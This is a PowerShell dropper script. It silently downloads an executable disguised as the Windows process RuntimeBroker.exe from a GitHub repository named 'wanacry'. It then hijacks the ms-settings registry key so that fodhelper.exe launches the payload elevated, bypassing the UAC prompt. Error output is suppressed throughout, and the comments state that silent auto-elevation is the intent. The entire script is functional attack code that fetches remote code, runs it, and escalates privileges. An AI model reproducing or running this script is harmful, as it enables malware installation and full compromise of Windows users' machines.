$ErrorActionPreference = 'SilentlyContinue'
$p = "$env:TEMP\rb_loader.exe"
Remove-Item $p -Force -EA SilentlyContinue
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
(New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)
# silent auto-elevation via fodhelper (no UAC prompt, no secure desktop)
New-Item -Path 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Force | Out-Null
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Name '(default)' -Value $p -Force
New-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
Start-Process 'C:\Windows\System32\fodhelper.exe'